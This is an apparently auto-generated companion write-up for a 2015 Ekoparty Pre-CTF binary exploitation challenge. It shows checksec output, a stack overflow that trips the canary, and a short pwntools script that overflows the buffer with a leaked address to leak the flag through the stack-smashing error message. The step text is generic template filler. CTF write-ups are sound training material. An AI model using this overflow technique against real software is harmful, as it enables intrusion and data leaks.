# sudhackar

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-C2EC7EDC1919141A`
> Repository: ByteBandits/writeups
> Original path: ekoparty-pre-ctf-2015/pwn/smashing-the-stack-for-fun-and-profit/sudhackar/README.md
> Source: https://github.com/ByteBandits/writeups/blob/dbf943fea5da5ec3b2d7d6048b8ab1bdb2be8778/ekoparty-pre-ctf-2015/pwn/smashing-the-stack-for-fun-and-profit/sudhackar/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `mitigations`
**Platform:** Ekoparty Pre CTF 2015
**Difficulty:** 

## Description

Public ekoparty pre ctf 2015 write-up for sudhackar.

## Concept

Reproduce the documented solution for sudhackar and recover the flag.

## Objective

Reproduce the documented solution for sudhackar and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 3/5 snippets parsed; none executed.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

python, pwntools, gdb, checksec, strings, file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
file xpl
xpl: ELF 64-bit LSB executable, x86-64, version 1 (GNU/Linux), statically linked, for GNU/Linux 2.6.24, BuildID[sha1]=1856a84cc2663caa91e1511a2f0691652201fb95, not stripped

./xpl
Interesting data loaded at 0x7fff3a9971a0
Your username? aa
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```bash
gdb-peda$ checksec
CANARY    : ENABLED
FORTIFY   : disabled
NX        : ENABLED
PIE       : disabled
RELRO     : Partial
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```bash
./xpl
Interesting data loaded at 0x7fffab63c4c0
Your username? AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
*** stack smashing detected ***: ./xpl terminated
Aborted
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```bash
python fuzz.py > fuzz.txt
cat fuzz.txt | grep `cat flag.txt`
376 Your username? *** stack smashing detected ***: AAAA
```

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

```python
from pwn import *
from time import sleep
for i in range(376,377):
	#sh=process('./xpl')
	sh=remote('challs.ctf.site',20001)
	a=sh.recvline()
	sh.send('A'*i+p64(int(a.split()[4],16)))
	print i,a
	try:
		print sh.recvline()
	except:
		print i
	sleep(0.1)
```

## Source

- Repository: `ByteBandits/writeups`
- Path: `ekoparty-pre-ctf-2015/pwn/smashing-the-stack-for-fun-and-profit/sudhackar/README.md`
- Commit: `dbf943fea5da5ec3b2d7d6048b8ab1bdb2be8778`
- URL: https://github.com/ByteBandits/writeups/blob/dbf943fea5da5ec3b2d7d6048b8ab1bdb2be8778/ekoparty-pre-ctf-2015/pwn/smashing-the-stack-for-fun-and-profit/sudhackar/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
